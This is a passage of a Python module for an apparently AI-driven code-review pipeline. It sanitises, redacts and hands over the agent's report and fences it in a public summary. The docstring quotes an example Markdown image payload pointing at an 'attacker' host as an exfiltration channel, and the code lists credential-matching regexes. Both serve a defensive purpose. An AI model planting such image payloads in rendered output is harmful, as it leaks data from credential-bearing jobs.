"""An agent's review report: its record, its handoff between jobs, and its summary.

Decision 0100: provider- and agent-neutral. An agent adapter translates whatever its
agent produced into an ``ExecutionResult`` (or ``AgentReport`` directly); the neutral
core owns budget validation and completion classification (``evaluate_execution``),
structured execution facts on ``AgentReport`` (``usage``, ``budget``, ``coverage``,
``diagnostic``, ``budget_exhausted``, ``provider_complete``), bounding, atomic
``meta.json`` handoff persistence, and summary rendering. Everything after adapter
translation is the same for every agent and every provider.

**The summary is literal text.** A summary is public and renders Markdown, including
images, so a report that echoes attacker-supplied text could carry
`![](https://attacker/?q=...)`, fetched when the page renders, with no click: an
exfiltration channel out of a credential-bearing job (Decision 0094 rule 22). So the
report is published as literal text inside one fenced block owned here. Nothing inside a
code fence is interpreted, so no image, link or scheme in the report can cause a fetch.

That shape replaced one that scanned for fences and escaped only the lines it believed
were outside them. It was wrong twice: a fence opened inside a list item is closed by
the next unindented line, because that line cannot continue the item lazily, and the
scanner passed an image through. The fence is instead chosen **longer than the longest
run of backticks anywhere in the report**, so no line in it can close the block -- one
invariant, checkable in one line, rather than a container-aware parser. The cost is
accepted: headings are not headings and references are not links.

**The handoff is untrusted.** The job that writes it ran the model, so the job that
reads it reads it through a directory descriptor, without following links, as bounded
regular files, and treats anything unexpected as an unavailable report. The status
record is written last, after the whole report: a cancelled job can still upload what
it wrote, and a report cut off mid-write must not travel beside `complete`.
"""

from __future__ import annotations

import errno
import json
import math
import os
import pathlib
import re
import stat
import unicodedata
from collections.abc import Iterable, Sequence
from typing import NamedTuple

STATUSES = frozenset({"complete", "incomplete", "unavailable"})
COVERAGES = frozenset({"unknown", "unverified", "verified"})
BUDGET_COMPLIANCES = frozenset(
    {"compliant", "exceeded", "unknown", "unconfigured", "config_error"}
)
_SCHEMA_V2_FLAG = "schema=2"
_SCHEMA_V2_KEYS = frozenset(
    {
        "schema_version",
        "coverage",
        "budget_exhausted",
        "provider_complete",
        "budget_compliance",
        "reason",
        "diagnostic",
        "usage",
        "budget",
    }
)
# What a summary shows of a report.
REPORT_BYTES = 65536
# What the delivering job receives. Three UTF-8 bytes can carry one UTF-16 unit, so a
# text cut here still holds more than a comment's 60,000-unit budget, and that comment's
# own truncation notice stays true. The reader accepts at most 256 KiB.
HANDOFF_BYTES = 192 * 1024
_HANDOFF_READ_BYTES = 256 * 1024
_DIAGNOSTIC_RENDER_BYTES = 4096
_DIAGNOSTIC_META_BYTES = 16384
_PROVIDER_STATUS_META_BYTES = 4096
_MIN_FENCE = 3
_BACKTICK_RUN = re.compile(r"`+")
# What a credential is made of, for running a match on to the end of its word.
_TOKEN_CHARACTER = re.compile(r"[A-Za-z0-9_-]")
# What counts as invisible is decided by category, not by a list: an enumerated class
# missed tag characters, the soft hyphen and others, and a token split by one survived
# redaction (a review finding on #353). Every control, format, surrogate, private-use and
# unassigned code point, and the line and paragraph separators, except a newline and a
# tab. These categories hold no character a review needs to show as itself.
_INVISIBLE_CATEGORIES = frozenset({"Cc", "Cf", "Cs", "Co", "Cn", "Zl", "Zp"})
# And the invisible characters whose category is a visible one: the combining grapheme
# joiner, Hangul fillers, Khmer inherent vowels, Mongolian free variation selectors and
# the variation selectors.
_INVISIBLE_EXTRA = frozenset(
    {"\u034f", "\u115f", "\u1160", "\u17b4", "\u17b5", "\u3164", "\uffa0"}
    | {chr(code) for code in range(0x180B, 0x1810)}
    | {chr(code) for code in range(0xFE00, 0xFE10)}
    | {chr(code) for code in range(0xE0100, 0xE01F0)}
)
_KEPT = frozenset("\n\t")

SecretPattern = tuple[re.Pattern[str], str]

# Credential shapes no single platform owns. Each adapter adds the shapes its own
# platform issues, so a new provider or agent brings its tokens without a core change.
GENERIC_SECRET_PATTERNS: tuple[SecretPattern, ...] = (
    (re.compile(r"(?:AKIA|ASIA)[A-Z0-9]{16}"), "AWS key id"),
    (re.compile(r"xox[abpsr]-[A-Za-z0-9-]{10,}"), "Slack token"),
    (
        re.compile(
            r"eyJ[A-Za-z0-9_-]{10,2000}\.eyJ[A-Za-z0-9_-]{10,4000}\.[A-Za-z0-9_-]{10,2000}"
        ),
        "JWT",
    ),
    (
        re.compile(
            r"-----BEGIN [A-Z ]*PRIVATE KEY-----.*?-----END [A-Z ]*PRIVATE KEY-----",
            re.DOTALL,
        ),
        "private key",
    ),
)

_META_FILENAME = "meta.json"
_DEFAULT_UNAVAILABLE_REASON = "The review finished, but its report is unavailable."
_INVALID_META_REASON = (
    "The review finished, but its handoff metadata is invalid or unreadable."
)
_NO_FINAL_TEXT_REASON = "The reviewer produced no final text."
_STATIC_UNAVAILABLE_REASONS = frozenset(
    {
        _DEFAULT_UNAVAILABLE_REASON,
        "The review finished, but its required handoff metadata is missing.",
        _INVALID_META_REASON,
        "The review handoff contained contradictory or unverified metadata.",
        _NO_FINAL_TEXT_REASON,
        "The execution output was not a list of turns.",
        (
            "The reviewer produced no execution output: it failed before writing\n"
            "one, so there is nothing to publish. The job's logs hold the reason."
        ),
    }
)


def _invisible(character: str) -> bool:
    """Return whether ``character`` cannot be seen as itself in a public output."""
    if character in _KEPT:
        return False
    return (
        character in _INVISIBLE_EXTRA
        or unicodedata.category(character) in _INVISIBLE_CATEGORIES
    )


def _escaped(character: str) -> str:
    """Return ``character`` as a visible escape, or itself if it can be seen."""
    if not _invisible(character):
        return character
    code = ord(character)
    return f"\\u{code:04x}" if code <= 0xFFFF else f"\\U{code:08x}"


def _widened(pattern: re.Pattern[str], skeleton: str) -> list[tuple[int, int]]:
    """Return ``pattern``'s matches in ``skeleton``, each run on to the end of its word."""
    spans = []
    reach = -1
    for match in pattern.finditer(skeleton):
        start, end = match.span()
        if end <= start or end <= reach:
            continue
        if _TOKEN_CHARACTER.match(skeleton[end - 1]):
            while end < len(skeleton) and _TOKEN_CHARACTER.match(skeleton[end]):
                end += 1
        reach = end
        spans.append((start, end))
    return spans


def _redacted(text: str, patterns: Iterable[SecretPattern]) -> tuple[str, int]:
    """Return ``text`` with every credential shape redacted, and how many were.

    Matched on the text with invisible characters removed, then applied to the text as
    written, so a token split by one is still redacted rather than escaped into view.
    """
    kept = [index for index, character in enumerate(text) if not _invisible(character)]
    skeleton = "".join(text[index] for index in kept)
    spans = sorted(
        (kept[start], kept[end - 1] + 1, kind)
        for pattern, kind in patterns
        for start, end in _widened(pattern, skeleton)
    )
    parts: list[str] = []
    position = 0
    count = 0
    for start, end, kind in spans:
        if start < position:
            position = max(position, end)
            continue
        parts.extend((text[position:start], f"[redacted: {kind}]"))
        position = end
        count += 1
    parts.append(text[position:])
    return "".join(parts), count


class ExecutionBudget(NamedTuple):
    """Configured execution budget for an agent run."""

    max_turns: int | None = None


class ExecutionUsage(NamedTuple):
    """Measured execution usage reported by a provider."""

    turns: int | None = None
    cost_usd: float | None = None
    provider_status: str | None = None


class ExecutionResult(NamedTuple):
    """Provider-neutral normalized outcome of an agent execution."""

    provider_complete: bool
    report_text: str = ""
    partial_text: str = ""
    diagnostic: str = ""
    usage: ExecutionUsage | None = None
    budget_exhausted: bool = False


class AgentReport(NamedTuple):
    """What an agent produced, as every later step needs it.

    ``status`` is ``complete`` (the agent finished and said so), ``incomplete`` (it
    produced text but did not finish) or ``unavailable`` (there is no report, and
    ``reason`` says why). ``cut`` says the text was shortened before it got here.

    A NamedTuple rather than a dataclass: the repository's test harness imports scripts
    by path without registering them in `sys.modules`, and a dataclass with postponed
    annotations resolves its module through `sys.modules` at class creation.
    """

    status: str
    text: str
    cut: bool
    reason: str = ""
    usage: ExecutionUsage | None = None
    budget: ExecutionBudget | None = None
    coverage: str = "unknown"
    diagnostic: str = ""
    budget_exhausted: bool = False
    provider_complete: bool | None = None
    budget_compliance: str = "unconfigured"


def _is_valid_nonneg_int(value: object) -> bool:
    return isinstance(value, int) and not isinstance(value, bool) and value >= 0


def _valid_nonneg_cost(value: object) -> tuple[bool, float | None]:
    if value is None:
        return True, None
    if not isinstance(value, (int, float)) or isinstance(value, bool):
        return False, None
    try:
        parsed = float(value)
    except OverflowError:
        return False, None
    if not math.isfinite(parsed) or parsed < 0:
        return False, None
    return True, parsed


def _sanitize_usage(
    usage: ExecutionUsage | None,
) -> tuple[bool, ExecutionUsage | None, str]:
    if usage is None:
        return True, None, ""
    valid = True
    turns: int | None = None
    if usage.turns is not None:
        if _is_valid_nonneg_int(usage.turns):
            turns = usage.turns
        else:
            valid = False
    cost_ok, cost_usd = _valid_nonneg_cost(usage.cost_usd)
    if not cost_ok:
        valid = False
    provider_status: str | None = None
    if usage.provider_status is not None:
        if isinstance(usage.provider_status, str):
            provider_status = usage.provider_status
        else:
            valid = False
    sanitized = (
        ExecutionUsage(
            turns=turns,
            cost_usd=cost_usd,
            provider_status=provider_status,
        )
        if (turns is not None or cost_usd is not None or provider_status is not None)
        else None
    )
    return valid, sanitized, "" if valid else "Execution usage telemetry is invalid."


def _configured_turns(budget: ExecutionBudget | None) -> int | None:
    if (
        budget is not None
        and isinstance(budget.max_turns, int)
        and not isinstance(budget.max_turns, bool)
    ):
        return budget.max_turns
    return None


def _format_turns_part(turns: int | None, configured_turns: int | None) -> str | None:
    if turns is not None:
        if configured_turns is not None:
            return f"turns={turns}/{configured_turns}"
        return f"turns={turns}"
    if configured_turns is not None:
        return f"configured_turns={configured_turns}"
    return None


def format_usage(
    usage: ExecutionUsage | None, budget: ExecutionBudget | None = None
) -> str:
    """Render a concise human-readable usage summary from structured facts."""
    configured_turns = _configured_turns(budget)
    turns = (
        usage.turns if usage is not None and _is_valid_nonneg_int(usage.turns) else None
    )
    cost_ok, cost_usd = (
        _valid_nonneg_cost(usage.cost_usd) if usage is not None else (True, None)
    )
    if not cost_ok:
        cost_usd = None
    if turns is None and cost_usd is None and configured_turns is None:
        return ""
    parts: list[str] = []
    turns_part = _format_turns_part(turns, configured_turns)
    if turns_part is not None:
        parts.append(turns_part)
    if (
        usage is not None
        and isinstance(usage.provider_status, str)
        and usage.provider_status
    ):
        parts.append(f"subtype={usage.provider_status}")
    if cost_usd is not None:
        parts.append(f"cost_usd={cost_usd:.4f}")
    if not parts:
        return ""
    return "Execution usage: " + ", ".join(parts) + "."


def _bounded_render_diagnostic(text: str) -> str:
    encoded = text.encode("utf-8")
    if len(encoded) <= _DIAGNOSTIC_RENDER_BYTES:
        return text
    truncated = encoded[:_DIAGNOSTIC_RENDER_BYTES].decode("utf-8", "ignore")
    return f"{truncated}\n[diagnostic truncated]"


def _is_valid_positive_budget(budget: ExecutionBudget | None) -> bool:
    if budget is None or budget.max_turns is None:
        return True
    return (
        isinstance(budget.max_turns, int)
        and not isinstance(budget.max_turns, bool)
        and budget.max_turns > 0
    )


def _incomplete_coverage_note(
    budget_exhausted: bool,
    budget_compliance: str,
    provider_complete: bool | None = None,
) -> str | None:
    if budget_exhausted:
        return (
            "Coverage: unknown/unverified (execution budget exceeded; "
            "remaining scope may be unexamined)."
        )
    if budget_compliance == "unknown":
        return (
            "Coverage: unknown/unverified (execution usage is missing under a "
            "configured budget; compliance is unknown)."
        )
    if budget_compliance == "config_error":
        return (
            "Coverage: unknown/unverified (execution budget configuration is invalid)."
        )
    if provider_complete is False:
        return (
            "Coverage: unknown/unverified (execution ended without provider "
            "completion)."
        )
    return None


def _empty_incomplete_report(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    usage_line: str,
    diagnostic: str,
    budget_compliance: str,
) -> AgentReport:
    if budget_exhausted:
        body = (
            "The reviewer exhausted its execution budget before emitting a "
            "final report; coverage is unknown/unverified."
        )
        if usage_line:
            body = f"{body}\n\n{usage_line}"
        return AgentReport(
            "incomplete",
            body,
            False,
            usage=result.usage,
            budget=budget,
            coverage="unknown",
            diagnostic=diagnostic,
            budget_exhausted=True,
            provider_complete=result.provider_complete,
            budget_compliance=budget_compliance,
        )
    if budget_compliance in ("unknown", "config_error"):
        sections = [_NO_FINAL_TEXT_REASON]
        if usage_line:
            sections.append(usage_line)
        coverage_note = _incomplete_coverage_note(
            budget_exhausted,
            budget_compliance,
            result.provider_complete,
        )
        if coverage_note:
            sections.append(coverage_note)
        return AgentReport(
            "incomplete",
            "\n\n".join(sections),
            False,
            usage=result.usage,
            budget=budget,
            coverage="unknown",
            diagnostic=diagnostic,
            budget_exhausted=False,
            provider_complete=result.provider_complete,
            budget_compliance=budget_compliance,
        )
    return unavailable(
        _NO_FINAL_TEXT_REASON,
        usage=result.usage,
        budget=budget,
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=result.provider_complete,
        budget_compliance=budget_compliance,
    )


def _incomplete_report(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    usage_line: str,
    *,
    budget_compliance: str = "unconfigured",
    config_error: str | None = None,
) -> AgentReport:
    diagnostic = result.diagnostic.strip()
    partial = result.partial_text.strip()
    report = result.report_text.strip()
    if not partial and not report and not diagnostic and not config_error:
        return _empty_incomplete_report(
            result,
            budget,
            budget_exhausted,
            usage_line,
            diagnostic,
            budget_compliance,
        )

    sections: list[str] = []
    if usage_line:
        sections.append(usage_line)
    if config_error:
        sections.append(f"Configuration error: {config_error}")
    coverage_note = _incomplete_coverage_note(
        budget_exhausted,
        budget_compliance,
        result.provider_complete,
    )
    if coverage_note:
        sections.append(coverage_note)
    if diagnostic:
        sections.append(
            f"Terminal diagnostic: {_bounded_render_diagnostic(diagnostic)}"
        )
    if partial and report and partial != report:
        sections.append(f"Earlier assistant evidence (unverified):\n{partial}")
        sections.append(f"Terminal result:\n{report}")
    elif partial or report:
        sections.append(partial or report)

    stored_diagnostic = diagnostic or (
        f"Configuration error: {config_error}" if config_error else ""
    )
    return AgentReport(
        "incomplete",
        "\n\n".join(sections),
        False,
        usage=result.usage,
        budget=budget,
        coverage="unknown",
        diagnostic=stored_diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=result.provider_complete,
        budget_compliance=budget_compliance,
    )


def _evaluate_budget_state(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    effective_config_error: str | None,
    *,
    usage_valid: bool = True,
) -> tuple[bool, str, bool]:
    if effective_config_error:
        return result.budget_exhausted, "config_error", False
    if budget is None or budget.max_turns is None:
        compliance = "exceeded" if result.budget_exhausted else "unconfigured"
        complete = (
            result.provider_complete and not result.budget_exhausted and usage_valid
        )
        return result.budget_exhausted, compliance, complete
    if result.budget_exhausted or (
        result.usage is not None
        and result.usage.turns is not None
        and result.usage.turns > budget.max_turns
    ):
        return True, "exceeded", False
    if not usage_valid or result.usage is None or result.usage.turns is None:
        return False, "unknown", False
    return False, "compliant", result.provider_complete


def evaluate_execution(
    result: ExecutionResult,
    budget: ExecutionBudget | None = None,
    *,
    config_error: str | None = None,
) -> AgentReport:
    """Apply provider-neutral execution policy to a normalized ``ExecutionResult``."""
    effective_config_error = config_error
    if not effective_config_error and not _is_valid_positive_budget(budget):
        effective_config_error = "ExecutionBudget.max_turns must be a positive integer."

    usage_valid, sanitized_usage, usage_error = _sanitize_usage(result.usage)
    diagnostic = result.diagnostic.strip()
    if usage_error:
        diagnostic = f"{diagnostic}; {usage_error}" if diagnostic else usage_error

    sanitized_result = ExecutionResult(
        provider_complete=result.provider_complete,
        report_text=result.report_text,
        partial_text=result.partial_text,
        diagnostic=diagnostic,
        usage=sanitized_usage,
        budget_exhausted=result.budget_exhausted,
    )

    budget_exhausted, budget_compliance, complete = _evaluate_budget_state(
        sanitized_result,
        budget,
        effective_config_error,
        usage_valid=usage_valid,
    )

    usage_line = format_usage(
        sanitized_usage,
        None if effective_config_error else budget,
    )

    if not complete:
        return _incomplete_report(
            sanitized_result,
            budget,
            budget_exhausted,
            usage_line,
            budget_compliance=budget_compliance,
            config_error=effective_config_error,
        )

    if not sanitized_result.report_text.strip():
        return unavailable(
            _NO_FINAL_TEXT_REASON,
            usage=sanitized_usage,
            budget=budget,
            diagnostic=diagnostic,
            budget_exhausted=False,
            provider_complete=True,
            budget_compliance=budget_compliance,
        )
    body = (
        f"{usage_line}\n\n{sanitized_result.report_text}"
        if usage_line
        else sanitized_result.report_text
    )
    return AgentReport(
        "complete",
        body,
        False,
        usage=sanitized_usage,
        budget=budget,
        coverage="unknown",
        diagnostic=diagnostic,
        budget_exhausted=False,
        provider_complete=True,
        budget_compliance=budget_compliance,
    )


def unavailable(
    reason: str,
    *,
    usage: ExecutionUsage | None = None,
    budget: ExecutionBudget | None = None,
    diagnostic: str = "",
    budget_exhausted: bool = False,
    provider_complete: bool | None = None,
    budget_compliance: str = "unconfigured",
) -> AgentReport:
    """Return a report that says there is no report, and why."""
    return AgentReport(
        "unavailable",
        "",
        False,
        reason,
        usage=usage,
        budget=budget,
        coverage="unknown",
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=provider_complete,
        budget_compliance=budget_compliance,
    )


def for_handoff(report: AgentReport) -> AgentReport:
    """Return ``report`` cut to what the handoff carries, the cut stated.

    Stated rather than inferred from length: sanitising can shrink a text below any
    length the reader would notice (a review finding on #353).
    """
    if report.status == "unavailable":
        return AgentReport(
            "unavailable",
            "",
            False,
            report.reason,
            usage=report.usage,
            budget=report.budget,
            coverage=report.coverage,
            diagnostic=report.diagnostic,
            budget_exhausted=report.budget_exhausted,
            provider_complete=report.provider_complete,
            budget_compliance=report.budget_compliance,
        )
    encoded = report.text.encode("utf-8")
    if len(encoded) <= HANDOFF_BYTES:
        return report
    text = encoded[:HANDOFF_BYTES].decode("utf-8", "ignore")
    return AgentReport(
        report.status,
        text,
        True,
        report.reason,
        usage=report.usage,
        budget=report.budget,
        coverage=report.coverage,
        diagnostic=report.diagnostic,
        budget_exhausted=report.budget_exhausted,
        provider_complete=report.provider_complete,
        budget_compliance=report.budget_compliance,
    )


def _redact_and_escape(
    text: str,
    secret_patterns: Sequence[SecretPattern] = (),
) -> str:
    cleaned, _ = _redacted(text, (*GENERIC_SECRET_PATTERNS, *secret_patterns))
    return "".join(_escaped(ch) for ch in cleaned)


def _sanitize_meta_text(
    text: str,
    secret_patterns: Sequence[SecretPattern] = (),
    *,
    limit: int = _DIAGNOSTIC_META_BYTES,
) -> str:
    cleaned = _redact_and_escape(text, secret_patterns)
    encoded = cleaned.encode("utf-8")
    if len(encoded) <= limit:
        return cleaned
    return encoded[:limit].decode("utf-8", "ignore")


def write_handoff(
    report: AgentReport,
    directory: pathlib.Path,
    *,
    secret_patterns: Iterable[SecretPattern] = (),
) -> None:
    """Write ``report`` into ``directory``, created here, its status record last.

    Created exclusively and never through a link: a directory that already exists was
    not made by this step. The status is the commit record, so it is written after the
    whole report.

    Each file is written whole under a staging name and only then renamed into place,
    so a reader finds it whole or not at all. A cut report's record is two lines, and
    its first line alone is a valid record of an uncut one: written in place, an
    interruption between them was read back as a finished, uncut review (a review finding on #353).
    """
    patterns = tuple(secret_patterns)
    redacted_text = (
        _redact_and_escape(report.text, patterns)
        if report.status != "unavailable"
        else ""
    )
    redacted_report = AgentReport(
        report.status,
        redacted_text,
        report.cut,
        report.reason,
        usage=report.usage,
        budget=report.budget,
        coverage=report.coverage,
        diagnostic=report.diagnostic,
        budget_exhausted=report.budget_exhausted,
        provider_complete=report.provider_complete,
        budget_compliance=report.budget_compliance,
    )
    bounded = for_handoff(redacted_report)
    status_lines = [bounded.status, _SCHEMA_V2_FLAG]
    if bounded.cut:
        status_lines.append("truncated")
    record = "\n".join(status_lines) + "\n"
    sanitized_usage: dict[str, object] | None = None
    if bounded.usage is not None:
        safe_turns = (
            bounded.usage.turns if _is_valid_nonneg_int(bounded.usage.turns) else None
        )
        cost_ok, safe_cost = _valid_nonneg_cost(bounded.usage.cost_usd)
        if not cost_ok:
            safe_cost = None
        safe_provider_status = (
            _sanitize_meta_text(
                bounded.usage.provider_status,
                patterns,
                limit=_PROVIDER_STATUS_META_BYTES,
            )
            if isinstance(bounded.usage.provider_status, str)
            else None
        )
        sanitized_usage = {
            "turns": safe_turns,
            "cost_usd": safe_cost,
            "provider_status": safe_provider_status,
        }
    meta = {
        "schema_version": 2,
        "coverage": bounded.coverage,
        "budget_exhausted": bounded.budget_exhausted,
        "provider_complete": bounded.provider_complete,
        "budget_compliance": bounded.budget_compliance,
        "reason": _sanitize_meta_text(bounded.reason, patterns),
        "diagnostic": _sanitize_meta_text(bounded.diagnostic, patterns),
        "usage": sanitized_usage,
        "budget": (
            {"max_turns": bounded.budget.max_turns}
            if bounded.budget is not None
            else None
        ),
    }
    meta_json = json.dumps(meta, sort_keys=True, allow_nan=False) + "\n"
    if len(meta_json.encode("utf-8")) > _HANDOFF_READ_BYTES:
        raise ValueError("handoff metadata exceeds read limit")
    directory.mkdir(parents=True)
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW
    for name, content in (
        ("report.txt", bounded.text),
        (_META_FILENAME, meta_json),
        ("status", record),
    ):
        staged = directory / f".{name}.partial"
        descriptor = os.open(staged, flags, 0o644)
        with os.fdopen(descriptor, "w", encoding="utf-8") as stream:
            stream.write(content)
        # Atomic on one filesystem: the published name appears with all its bytes.
        os.rename(staged, directory / name)


def _read_bounded(name: str, directory: int) -> str | None:
    """Return a regular file's text, bounded, or None for anything else."""
    try:
        descriptor = os.open(
            name,
            os.O_RDONLY | os.O_NOFOLLOW | getattr(os, "O_NONBLOCK", 0),
            dir_fd=directory,
        )
    except OSError as error:
        if error.errno in (errno.ENOENT, errno.ELOOP, errno.ENOTDIR):
            return None
        raise
    try:
        if not stat.S_ISREG(os.fstat(descriptor).st_mode):
            return None
        raw = os.read(descriptor, _HANDOFF_READ_BYTES + 1)
    finally:
        os.close(descriptor)
    if len(raw) > _HANDOFF_READ_BYTES:
        return None
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        # The writer writes UTF-8, so bytes that are not are a corrupted handoff, and
        # decoded with replacement they read as a finished review (a review finding on
        # #353).
        return None


def _entry_present(name: str, directory: int) -> bool:
    try:
        os.lstat(name, dir_fd=directory)
    except FileNotFoundError:
        return False
    except OSError:
        return True
    return True


def _read_handoff_files(
    directory: pathlib.Path,
) -> tuple[str | None, str | None, str | None, bool] | None:
    try:
        descriptor = os.open(
            directory, os.O_RDONLY | getattr(os, "O_DIRECTORY", 0) | os.O_NOFOLLOW
        )
    except OSError:
        return None
    try:
        meta_present = _entry_present(_META_FILENAME, descriptor)
        return (
            _read_bounded("status", descriptor),
            _read_bounded("report.txt", descriptor),
            _read_bounded(_META_FILENAME, descriptor),
            meta_present,
        )
    except OSError:
        # Present but unreadable is still no report: the poster must say so rather
        # than fail before posting anything (a review finding on #353).
        return None
    finally:
        os.close(descriptor)


def _is_opt_int(value: object) -> bool:
    return value is None or (isinstance(value, int) and not isinstance(value, bool))


def _is_opt_number(value: object) -> bool:
    return value is None or (
        isinstance(value, (int, float)) and not isinstance(value, bool)
    )


def _parse_usage_dict(raw_usage: object) -> tuple[bool, ExecutionUsage | None]:
    if raw_usage is None:
        return True, None
    if not isinstance(raw_usage, dict):
        return False, None
    turns = raw_usage.get("turns")
    cost_usd = raw_usage.get("cost_usd")
    provider_status = raw_usage.get("provider_status")
    if (
        not _is_opt_int(turns)
        or (turns is not None and turns < 0)
        or not _is_opt_number(cost_usd)
        or (provider_status is not None and not isinstance(provider_status, str))
    ):
        return False, None
    parsed_cost: float | None = None
    if cost_usd is not None:
        try:
            parsed_cost = float(cost_usd)
        except OverflowError:
            return False, None
        if not math.isfinite(parsed_cost) or parsed_cost < 0:
            return False, None
    return True, ExecutionUsage(
        turns=turns,
        cost_usd=parsed_cost,
        provider_status=provider_status,
    )


def _parse_budget_dict(
    raw_budget: object,
    *,
    allow_non_positive: bool = False,
) -> tuple[bool, ExecutionBudget | None]:
    if raw_budget is None:
        return True, None
    if not isinstance(raw_budget, dict):
        return False, None
    max_turns = raw_budget.get("max_turns")
    if not _is_opt_int(max_turns) or (
        not allow_non_positive and max_turns is not None and max_turns <= 0
    ):
        return False, None
    return True, ExecutionBudget(max_turns=max_turns)


def _reject_nonfinite(_constant: str) -> object:
    raise ValueError("non-finite JSON constant")


class _HandoffMetaFields(NamedTuple):
    coverage: str
    diagnostic: str
    reason: str
    budget_exhausted: bool
    provider_complete: bool | None
    budget_compliance: str


class _ParsedHandoffMeta(NamedTuple):
    coverage: str
    usage: ExecutionUsage | None
    budget: ExecutionBudget | None
    diagnostic: str
    budget_exhausted: bool
    provider_complete: bool | None
    budget_compliance: str
    reason: str


def _validate_handoff_meta_fields(
    meta: dict[str, object],
) -> _HandoffMetaFields | None:
    raw_coverage = meta.get("coverage")
    raw_diagnostic = meta.get("diagnostic")
    raw_reason = meta.get("reason")
    raw_exhausted = meta.get("budget_exhausted")
    raw_provider_complete = meta.get("provider_complete")
    raw_compliance = meta.get("budget_compliance")
    if (
        not isinstance(raw_coverage, str)
        or raw_coverage not in COVERAGES
        or raw_coverage == "verified"
        or not isinstance(raw_diagnostic, str)
        or not isinstance(raw_reason, str)
        or not isinstance(raw_exhausted, bool)
        or (
            raw_provider_complete is not None
            and not isinstance(raw_provider_complete, bool)
        )
        or not isinstance(raw_compliance, str)
        or raw_compliance not in BUDGET_COMPLIANCES
    ):
        return None
    return _HandoffMetaFields(
        coverage=raw_coverage,
        diagnostic=raw_diagnostic,
        reason=raw_reason,
        budget_exhausted=raw_exhausted,
        provider_complete=raw_provider_complete,
        budget_compliance=raw_compliance,
    )


def _parse_handoff_meta(
    meta_raw: str | None,
    *,
    require_schema_v2: bool = True,
) -> _ParsedHandoffMeta | None:
    if meta_raw is None:
        if require_schema_v2:
            return None
        return _ParsedHandoffMeta(
            coverage="unknown",
            usage=None,
            budget=None,
            diagnostic="",
            budget_exhausted=False,
            provider_complete=None,
            budget_compliance="unconfigured",
            reason="",
        )
    try:
        meta = json.loads(meta_raw, parse_constant=_reject_nonfinite)
    except (ValueError, RecursionError):
        return None
    if not isinstance(meta, dict):
        return None
    schema_version = meta.get("schema_version")
    if (
        not isinstance(schema_version, int)
        or isinstance(schema_version, bool)
        or schema_version != 2
    ):
        return None
    if not _SCHEMA_V2_KEYS.issubset(meta.keys()):
        return None
    fields = _validate_handoff_meta_fields(meta)
    if fields is None:
        return None
    usage_ok, usage = _parse_usage_dict(meta.get("usage"))
    budget_ok, budget = _parse_budget_dict(
        meta.get("budget"),
        allow_non_positive=(fields.budget_compliance == "config_error"),
    )
    if not usage_ok or not budget_ok:
        return None
    return _ParsedHandoffMeta(
        coverage=fields.coverage,
        usage=usage,
        budget=budget,
        diagnostic=fields.diagnostic,
        budget_exhausted=fields.budget_exhausted,
        provider_complete=fields.provider_complete,
        budget_compliance=fields.budget_compliance,
        reason=fields.reason,
    )


def _has_contradictory_complete_meta(
    usage: ExecutionUsage | None,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    provider_complete: bool | None,
    budget_compliance: str,
) -> bool:
    if budget_exhausted or provider_complete is False:
        return True
    if budget_compliance in ("exceeded", "unknown", "config_error"):
        return True
    if budget_compliance == "compliant":
        if (
            budget is None
            or budget.max_turns is None
            or budget.max_turns <= 0
            or usage is None
            or usage.turns is None
            or usage.turns > budget.max_turns
        ):
            return True
    elif budget_compliance == "unconfigured":
        if budget is not None and budget.max_turns is not None:
            return True
    return False


def _parse_handoff_status(
    status: str | None,
    text: str | None,
) -> tuple[str, list[str]] | None:
    # The status record: its first line, then optional `schema=2` and `truncated`.
    lines = [] if status is None else status.split("\n")
    flags = [line for line in lines[1:] if line]
    if (
        text is None
        or not lines
        or lines[0] not in STATUSES
        or any(flag not in (_SCHEMA_V2_FLAG, "truncated") for flag in flags)
    ):
        return None
    return lines[0], flags


def read_handoff(directory: pathlib.Path) -> AgentReport:
    """Return the handed-over report, or an unavailable one for anything odd.

    A missing directory is the normal case of a reviewing job that ended before it
    handed anything over, so it is a report that says so rather than an error.
    """
    missing = unavailable(_DEFAULT_UNAVAILABLE_REASON)
    files = _read_handoff_files(directory)
    if files is None:
        return missing
    status, text, meta_raw, meta_present = files
    parsed_status = _parse_handoff_status(status, text)
    if parsed_status is None:
        return missing
    report_status, flags = parsed_status
    is_schema_v2 = _SCHEMA_V2_FLAG in flags
    if is_schema_v2 and not meta_present:
        return unavailable(
            "The review finished, but its required handoff metadata is missing."
        )
    if not is_schema_v2 and meta_present:
        return unavailable(_INVALID_META_REASON)
    parsed_meta = _parse_handoff_meta(meta_raw, require_schema_v2=is_schema_v2)
    if parsed_meta is None:
        return unavailable(_INVALID_META_REASON)
    if report_status == "unavailable":
        static_reason = (
            parsed_meta.reason
            if parsed_meta.reason in _STATIC_UNAVAILABLE_REASONS
            else _DEFAULT_UNAVAILABLE_REASON
        )
        return unavailable(
            static_reason,
            usage=parsed_meta.usage,
            budget=parsed_meta.budget,
            diagnostic=parsed_meta.diagnostic,
            budget_exhausted=parsed_meta.budget_exhausted,
            provider_complete=parsed_meta.provider_complete,
            budget_compliance=parsed_meta.budget_compliance,
        )
    if (
        report_status == "complete"
        and is_schema_v2
        and _has_contradictory_complete_meta(
            parsed_meta.usage,
            parsed_meta.budget,
            parsed_meta.budget_exhausted,
            parsed_meta.provider_complete,
            parsed_meta.budget_compliance,
        )
    ):
        return unavailable(
            "The review handoff contained contradictory or unverified metadata."
        )
    if text is None:
        return missing
    return AgentReport(
        report_status,
        text,
        "truncated" in flags,
        usage=parsed_meta.usage,
        budget=parsed_meta.budget,
        coverage=parsed_meta.coverage,
        diagnostic=parsed_meta.diagnostic,
        budget_exhausted=parsed_meta.budget_exhausted,
        provider_complete=parsed_meta.provider_complete,
        budget_compliance=parsed_meta.budget_compliance,
    )


def enclosing_fence(text: str) -> str:
    """Return a backtick fence no line of ``text`` can close.

    CommonMark closes a fenced block at a line whose first non-space run is the same
    character and **at least as long** as the opening one. A fence longer than the
    longest run of backticks anywhere in ``text`` therefore has no possible closing
